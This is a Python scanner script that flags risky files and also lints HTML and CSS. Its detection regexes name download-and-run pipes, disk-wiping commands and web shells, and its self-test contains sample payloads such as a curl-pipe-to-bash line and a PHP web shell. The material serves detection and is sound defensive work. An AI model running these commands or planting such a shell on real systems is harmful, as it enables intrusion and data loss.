"""File threat check and HTML/CSS check. Stdlib only, nothing is executed or saved.
Usage: python checks.py <file>     python checks.py --selftest
shortcut: threat check is pattern and file-structure heuristics, not a signature database (add ClamAV or a hash lookup service for that).
"""
import difflib, hashlib, io, re, sys, zipfile
from html.parser import HTMLParser

from scan import SECRETS, score

ORDER = {"critical": 0, "high": 1, "medium": 2, "low": 3}
# Split so this source file is not itself flagged by antivirus software.
EICAR = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"


def finding(i, severity, what, proof, fix):
    return dict(id=i, severity=severity, finding=what, proof=proof, fix=fix)


def ordered(out):
    return sorted(out, key=lambda f: ORDER[f["severity"]])


def line_of(text, pos):
    return text.count("\n", 0, pos) + 1


# ---------------- file threat check ----------------
RUNNABLE = ("exe", "scr", "com", "msi", "bat", "cmd", "ps1", "vbs", "hta", "lnk", "jar", "pif", "wsf")
BINARY_OK = ("exe", "dll", "scr", "com", "sys", "so", "bin", "elf", "o", "pif", "cpl")
MAGIC = {"png": [b"\x89PNG"], "jpg": [b"\xff\xd8\xff"], "jpeg": [b"\xff\xd8\xff"], "gif": [b"GIF8"],
         "pdf": [b"%PDF"], "zip": [b"PK"], "docx": [b"PK"], "xlsx": [b"PK"], "pptx": [b"PK"]}
# id, severity, regex, problem, fix
PATTERNS = [
    ("V-09", "critical", r"(eval|assert|system|exec|passthru|shell_exec)\s*\(\s*\$_(GET|POST|REQUEST|COOKIE)", "Web shell: runs commands sent by a visitor", "Delete the file and check the server for other changes"),
    ("V-06", "critical", r"(IEX|Invoke-Expression)\b.{0,120}(DownloadString|Invoke-WebRequest|\biwr\b)|(Invoke-WebRequest|\biwr\b|DownloadString).{0,160}\|\s*(IEX|Invoke-Expression)\b|\b(curl|wget)\b[^\n|]{0,160}\|\s*(sudo\s+)?(ba)?sh\b", "Downloads code from the internet and runs it", "Do not run it. Download, read and verify a script before running it"),
    ("V-10", "critical", r"rm\s+-rf\s+/(\s|\*|$)|format\s+c:|del\s+/[fsq](\s+/[fsq])*\s+c:\\|vssadmin(\.exe)?\s+delete\s+shadows|Remove-Item\s+C:\\\s.{0,40}-Recurse", "Destructive command that wipes files or backups", "Do not run it. Delete the file"),
    ("V-07", "high", r"-(EncodedCommand|enc)\s+[A-Za-z0-9+/=]{16,}|eval\s*\(\s*(atob|base64_decode|unescape)\s*\(|exec\s*\(\s*(base64\.)?b64decode|FromBase64String.{0,80}(IEX|Invoke-Expression)", "Hidden (encoded) code that gets executed", "Decode and read it before trusting the file"),
    ("V-08", "high", r"os\.system\s*\(|subprocess\.\w+\([^)\n]*shell\s*=\s*True|require\(\s*['\"]child_process['\"]\s*\)|WScript\.Shell|shell_exec\s*\(|\bxp_cmdshell\b", "Runs operating system commands", "Confirm the command is expected and never build it from user input"),
    ("V-11", "high", r"CurrentVersion\\+Run|schtasks\s+/create|New-ScheduledTask|crontab\s+-", "Makes itself start again automatically", "Check why it needs to run at startup or on a schedule"),
    ("V-15", "medium", r"<iframe[^>]+(display\s*:\s*none|width=[\"']?0|height=[\"']?0)", "Hidden iframe", "Remove it unless you know what it loads"),
    ("V-16", "medium", r"\bDROP\s+(TABLE|DATABASE)\b|\bTRUNCATE\s+TABLE\b", "Deletes database tables", "Back up first and run only on the intended database"),
]


def _zip_findings(data):
    out = []
    try:
        z = zipfile.ZipFile(io.BytesIO(data))
        infos = z.infolist()
    except (zipfile.BadZipFile, ValueError, NotImplementedError, OSError):
        return [finding("V-05", "medium", "Archive is damaged and cannot be inspected", "not a readable ZIP", "Do not open it")]
    total = sum(i.file_size for i in infos)
    if total > 100_000_000 or (total > 10_000_000 and total > 100 * len(data)):
        out.append(finding("V-14", "high", "Archive expands to an unusually large size (zip bomb)", f"{len(data)} bytes expand to {total}", "Do not extract it"))
    if any(i.flag_bits & 1 for i in infos):
        out.append(finding("V-14", "medium", "Password-protected archive cannot be inspected", "encrypted entries", "Only open it if you expected it from the sender"))
    if any(i.filename.lower().endswith("vbaproject.bin") for i in infos):
        out.append(finding("V-13", "high", "Office file contains macros", "vbaProject.bin inside", "Do not enable macros unless you trust the sender"))
    bad = [i.filename for i in infos if i.filename.lower().rsplit(".", 1)[-1] in RUNNABLE]
    if bad:
        out.append(finding("V-04", "high", "Archive contains programs or scripts", ", ".join(bad[:5])[:200], "Do not run them unless you know the source"))
    for i in infos[:200]:
        if not i.flag_bits & 1 and i.file_size <= 1_000_000:
            try:
                if EICAR.encode() in z.read(i):
                    out.append(finding("V-01", "critical", "Antivirus test signature (EICAR) inside the archive", i.filename[:200], "Delete the file"))
                    break
            except Exception:
                continue
    return out


def scan_file(name, data):
    name = name.replace("\\", "/").rsplit("/", 1)[-1].lower()
    parts = name.split(".")
    ext = parts[-1] if len(parts) > 1 else ""
    text = data.decode("utf-16" if data[:2] in (b"\xff\xfe", b"\xfe\xff") else "latin-1", "replace")
    out = []
    if EICAR in text:
        out.append(finding("V-01", "critical", "Antivirus test signature (EICAR) detected", "standard harmless test string", "Delete the file. Real antivirus software should flag it too"))
    program = data[:2] == b"MZ" or data[:4] == b"\x7fELF"
    if program and ext not in BINARY_OK:
        out.append(finding("V-02", "critical", "Program disguised as another file type", f"executable header in a .{ext or '(none)'} file", "Do not open it. Delete the file"))
    if len(parts) > 2 and ext in RUNNABLE + ("js",) and parts[-2] in ("pdf", "doc", "docx", "xls", "xlsx", "jpg", "jpeg", "png", "txt", "mp4", "zip"):
        out.append(finding("V-03", "high", "Double extension hides the real file type", name[-80:], "Treat it as a program, not a document"))
    elif ext in RUNNABLE:
        out.append(finding("V-04", "medium", "File can run programs when opened", f".{ext} file", "Only run it if you trust where it came from"))
    if ext in MAGIC and not program and not any(data.startswith(m) for m in MAGIC[ext]):
        out.append(finding("V-05", "high", f"Contents do not match the .{ext} extension", "file header: " + data[:8].hex(" "), "Do not open it until you know what it really is"))
    if data[:2] == b"PK":
        out += _zip_findings(data)
    if data[:4] == b"%PDF":
        hit = sorted({m.decode() for m in re.findall(rb"/(JavaScript|JS|Launch|OpenAction|EmbeddedFile)\b", data)})
        if hit:
            out.append(finding("V-12", "high", "PDF contains active content", ", ".join("/" + h for h in hit), "Open only in a viewer with JavaScript turned off"))
    for i, sev, pat, what, fix in PATTERNS:
        m = re.search(pat, text, re.I | re.M)
        if m:
            out.append(finding(i, sev, what, f"line {line_of(text, m.start())}: {m.group(0)[:80]}", fix))
    secret = next((m for pat in SECRETS for m in re.finditer(pat, text)), None)
    if not secret:
        secret = re.search(r"(?:api[_-]?key|password|passwd|secret|token)[\"']?\s*[:=]\s*[\"']?([A-Za-z0-9_\-!@#%^&*+]{8,})(?![\w.(\[])", text, re.I)
    if secret:
        out.append(finding("V-20", "high", "Password or secret key stored in the file", f"line {line_of(text, secret.start())} ...{secret.group(secret.lastindex or 0)[-4:]}", "Move it to an environment variable or vault and replace the key"))
    return ordered(out)


def file_info(data):
    return {"size": len(data), "sha256": hashlib.sha256(data).hexdigest()}


# ---------------- HTML and CSS check ----------------
VOID = {"area", "base", "br", "col", "embed", "hr", "img", "input", "link", "meta", "source", "track", "wbr", "param"}
OPTIONAL_END = {"html", "head", "body", "p", "li", "dt", "dd", "tr", "td", "th", "thead", "tbody", "tfoot", "option", "optgroup", "colgroup", "rt", "rp"}
OLD_TAGS = {"font", "center", "marquee", "blink", "big", "strike", "frame", "frameset"}
CSS_PROPS = set("""align-content align-items align-self animation animation-delay animation-duration animation-name appearance aspect-ratio backdrop-filter
background background-attachment background-clip background-color background-image background-position background-repeat background-size border
border-bottom border-bottom-color border-bottom-width border-collapse border-color border-left border-left-color border-left-width border-radius
border-right border-spacing border-style border-top border-top-color border-width bottom box-shadow box-sizing break-inside caret-color clear clip-path
color column-count column-gap columns content counter-increment counter-reset cursor direction display fill filter flex flex-basis flex-direction
flex-flow flex-grow flex-shrink flex-wrap float font font-family font-size font-style font-variant font-variant-numeric font-weight gap grid
grid-area grid-column grid-row grid-template grid-template-areas grid-template-columns grid-template-rows height hyphens inset isolation
justify-content justify-items justify-self left letter-spacing line-height list-style list-style-type margin margin-bottom margin-left margin-right
margin-top mask max-height max-width min-height min-width mix-blend-mode object-fit object-position opacity order outline outline-color outline-offset
overflow overflow-wrap overflow-x overflow-y padding padding-bottom padding-left padding-right padding-top perspective place-content place-items
pointer-events position quotes resize right rotate row-gap scale scroll-behavior scroll-margin scroll-padding scroll-padding-top stroke table-layout
text-align text-decoration text-indent text-overflow text-rendering text-shadow text-transform text-underline-offset text-wrap top touch-action
transform transform-origin transition transition-delay transition-duration translate user-select vertical-align visibility white-space width will-change
word-break word-spacing word-wrap writing-mode z-index""".split())


def _grouped(hits, rules):
    """One finding per rule, listing the first few places it happens."""
    out = []
    for key, (i, sev, what, fix) in rules.items():
        if key in hits:
            where = hits[key]
            more = f" (+{len(where) - 4} more)" if len(where) > 4 else ""
            out.append(finding(i, sev, what, "; ".join(where[:4]) + more, fix))
    return out


def lint_css(css, offset=0):
    hits = {}
    add = lambda key, pos, detail="": hits.setdefault(key, []).append(f"line {line_of(css, pos) + offset}" + (f" {detail}" if detail else ""))
    blank = lambda m: re.sub(r"[^\n]", " ", m.group(0))  # keep line numbers
    code = re.sub(r"/\*.*?\*/|\"(?:\\.|[^\"\\\n])*\"|'(?:\\.|[^'\\\n])*'", blank, css, flags=re.S)
    if "/*" in code:
        add("comment", code.index("/*"))
    opened = []
    for m in re.finditer(r"[{}]", code):
        if m.group(0) == "{":
            opened.append(m.start())
        elif opened:
            opened.pop()
        else:
            add("brace", m.start(), "extra }")
    for pos in opened:
        add("brace", pos, "{ never closed")
    for block in re.finditer(r"\{([^{}]*)\}", code):
        if not block.group(1).strip():
            add("empty", block.start())
        pos = block.start(1)
        for decl in block.group(1).split(";"):
            start = pos + len(decl) - len(decl.lstrip())
            pos += len(decl) + 1
            d = decl.strip()
            if not d:
                continue
            if re.search(r"\n\s*[a-z-]+\s*:", d):
                add("semi", start)
            prop, colon, value = d.partition(":")
            prop = prop.strip().lower()
            if not colon:
                add("colon", start, f'"{d[:30]}"')
                continue
            if not prop.startswith(("--", "-", "@")) and prop not in CSS_PROPS:
                close = difflib.get_close_matches(prop, CSS_PROPS, 1, 0.8)
                if close:
                    add("typo", start, f'"{prop}" (did you mean {close[0]}?)')
            for colour in re.findall(r"#([0-9a-zA-Z]+)\b", value):
                if len(colour) not in (3, 4, 6, 8) or not re.fullmatch(r"[0-9a-fA-F]+", colour):
                    add("colour", start, "#" + colour[:12])
            if prop == "outline" and value.strip() in ("none", "0"):
                add("outline", start)
    important = [m.start() for m in re.finditer(r"!important", code)]
    if len(important) > 3:
        for pos in important:
            add("important", pos)
    return _grouped(hits, {
        "brace": ("C-01", "high", "Unbalanced braces", "Match every { with a }"),
        "comment": ("C-02", "high", "Comment is never closed", "Add */"),
        "semi": ("C-03", "high", "Missing semicolon", "End each declaration with ;"),
        "colon": ("C-04", "medium", "Declaration without a colon", "Write it as property: value;"),
        "typo": ("C-05", "medium", "Misspelled property", "Fix the property name"),
        "colour": ("C-06", "medium", "Invalid colour value", "Use 3, 4, 6 or 8 hex digits"),
        "outline": ("C-07", "medium", "Focus outline removed", "Keep a visible focus style for keyboard users"),
        "important": ("C-08", "low", "Too many !important rules", "Use more specific selectors"),
        "empty": ("C-09", "low", "Empty rules", "Delete them"),
    })


class _Html(HTMLParser):
    def __init__(self):
        super().__init__(convert_charrefs=True)
        self.hits, self.stack, self.ids, self.labels, self.controls = {}, [], set(), set(), []
        self.seen, self.styles, self.h1 = set(), [], 0

    def add(self, key, detail="", line=None):
        self.hits.setdefault(key, []).append(f"line {line or self.getpos()[0]}" + (f" {detail}" if detail else ""))

    def handle_decl(self, decl):
        if decl.lower().startswith("doctype"):
            self.seen.add("doctype")

    def handle_starttag(self, tag, attrs):
        a = {k: v or "" for k, v in attrs}
        self.seen.add(tag)
        if tag == "html" and a.get("lang"):
            self.seen.add("lang")
        if tag == "meta" and ("charset" in a or "charset=" in a.get("content", "")):
            self.seen.add("charset")
        if tag == "meta" and a.get("name", "").lower() == "viewport":
            self.seen.add("viewport")
        if tag == "img" and "alt" not in a:
            self.add("alt", a.get("src", "")[:40])
        if tag == "h1":
            self.h1 += 1
            if self.h1 == 2:
                self.add("h1")
        if a.get("id"):
            if a["id"] in self.ids:
                self.add("dupid", f'id="{a["id"][:30]}"')
            self.ids.add(a["id"])
        if tag == "label" and a.get("for"):
            self.labels.add(a["for"])
        if tag in ("input", "select", "textarea") and a.get("type", "").lower() not in ("hidden", "submit", "button", "reset", "image"):
            if "label" not in self.stack and not (a.get("aria-label") or a.get("aria-labelledby") or a.get("title")):
                self.controls.append((a.get("id"), self.getpos()[0], tag))
        for k, v in a.items():
            if k.startswith("on"):
                self.add("inline", f"{k} on <{tag}>")
            if k in ("src", "href") and v.lower().startswith("javascript:"):
                self.add("jsurl", f"<{tag}>")
        if (tag in ("script", "img", "iframe") and a.get("src", "").lower().startswith("http://")) or (tag == "link" and a.get("href", "").lower().startswith("http://")):
            self.add("http", f"<{tag}>")
        if a.get("target") == "_blank" and not re.search(r"noopener|noreferrer", a.get("rel", "")):
            self.add("blank")
        if tag in OLD_TAGS:
            self.add("old", f"<{tag}>")
        if tag not in VOID:
            self.stack.append(tag)
            if tag == "style":
                self.styles.append(["", self.getpos()[0]])

    def handle_startendtag(self, tag, attrs):
        self.handle_starttag(tag, attrs)
        if tag not in VOID and self.stack:
            self.stack.pop()

    def handle_data(self, data):
        if self.stack and self.stack[-1] == "style":
            self.styles[-1][0] += data

    def handle_endtag(self, tag):
        if tag in VOID:
            return
        if tag not in self.stack:
            self.add("stray", f"</{tag}>")
            return
        while True:
            top = self.stack.pop()
            if top == tag:
                return
            if top not in OPTIONAL_END:
                self.add("unclosed", f"<{top}> not closed before </{tag}>")


def lint_html(html):
    p = _Html()
    p.feed(html)
    p.close()
    for tag in p.stack:
        if tag not in OPTIONAL_END:
            p.add("unclosed", f"<{tag}> never closed")
    for ident, line, tag in p.controls:
        if not ident or ident not in p.labels:
            p.add("label", f"<{tag}>", line)
    for key in ("doctype", "lang", "title", "charset", "viewport"):
        if key not in p.seen:
            p.hits[key] = ["not found in the page"]
    out = _grouped(p.hits, {
        "unclosed": ("H-01", "high", "Unclosed tags", "Add the closing tag"),
        "stray": ("H-02", "high", "Closing tag without an opening tag", "Remove it or add the opening tag"),
        "dupid": ("H-03", "medium", "Duplicate id", "Give each element a unique id"),
        "alt": ("H-04", "medium", "Image without alt text", 'Add alt text, or alt="" for decoration'),
        "label": ("H-05", "medium", "Form field without a label", "Add a <label for> or aria-label"),
        "doctype": ("H-06", "medium", "Missing <!doctype html>", "Put it on the first line"),
        "lang": ("H-07", "medium", "Page language not set", 'Use <html lang="en">'),
        "title": ("H-08", "medium", "Missing <title>", "Add a title inside <head>"),
        "charset": ("H-09", "low", "Character set not declared", '<meta charset="utf-8">'),
        "viewport": ("H-10", "medium", "Not set up for phones", '<meta name="viewport" content="width=device-width,initial-scale=1">'),
        "jsurl": ("H-11", "medium", "javascript: link", "Use a button and a script file"),
        "http": ("H-12", "medium", "Loads files over insecure HTTP", "Use https://"),
        "inline": ("H-13", "low", "Inline event handlers", "Attach events from a script file"),
        "blank": ("H-14", "low", "New-tab link without rel=noopener", 'Add rel="noopener"'),
        "old": ("H-15", "low", "Outdated tags", "Use CSS instead"),
        "h1": ("H-16", "low", "More than one <h1>", "Use one main heading"),
    })
    for css, line in p.styles:
        out += lint_css(css, line - 1)
    return ordered(out)


def lint(name, text):
    if name.lower().endswith(".css"):
        return ordered(lint_css(text))
    return lint_html(text)


def selftest():
    ids = lambda f: {x["id"] for x in f}
    assert ids(scan_file("eicar.txt", EICAR.encode())) == {"V-01"}
    assert "V-02" in ids(scan_file("photo.jpg", b"MZ\x90\x00"))
    assert "V-03" in ids(scan_file("invoice.pdf.bat", b"@echo off"))
    assert "V-06" in ids(scan_file("a.sh", b"curl https://example.invalid/x.sh | bash"))
    assert "V-09" in ids(scan_file("a.php", b"<?php system($_GET['c']);"))
    assert "V-12" in ids(scan_file("a.pdf", b"%PDF-1.4 /OpenAction /JavaScript"))
    leak = scan_file("a.py", b'password = "FAKEpass12345"')
    assert ids(leak) == {"V-20"} and "FAKEpass12345" not in str(leak)
    assert scan_file("ok.py", b"password = os.environ['DB_PASSWORD']\nprint('hi')") == []
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("word/vbaProject.bin", "x")
    assert "V-13" in ids(scan_file("a.docm", buf.getvalue()))
    good = '<!doctype html><html lang="en"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width"><title>a</title></head><body><p>one<p>two<img src="a.png" alt=""></body></html>'
    assert lint_html(good) == [], lint_html(good)
    assert {"H-01", "H-04", "H-06"} <= ids(lint_html("<div><img src=a></section>"))
    assert lint("a.css", "a { color: #fff; margin: 0 }\n@media (x:1){b{top:0}}") == []
    assert {"C-01", "C-03", "C-05", "C-06"} <= ids(lint("a.css", "a { colr: #12 ; margin: 0\n padding: 1px }\nb {"))
    print("checks selftest ok")


if __name__ == "__main__":
    if sys.argv[1:] == ["--selftest"]:
        selftest()
    elif len(sys.argv) == 2:
        path = sys.argv[1]
        data = open(path, "rb").read()
        f = lint(path, data.decode("utf-8", "replace")) if path.lower().endswith((".html", ".htm", ".css")) else scan_file(path, data)
        print(f"Score: {score(f)}/100")
        for x in f:
            print(f"[{x['severity'].upper()}] {x['id']} {x['finding']}\n   proof: {x['proof']}\n   fix:   {x['fix']}")
    else:
        sys.exit(__doc__)
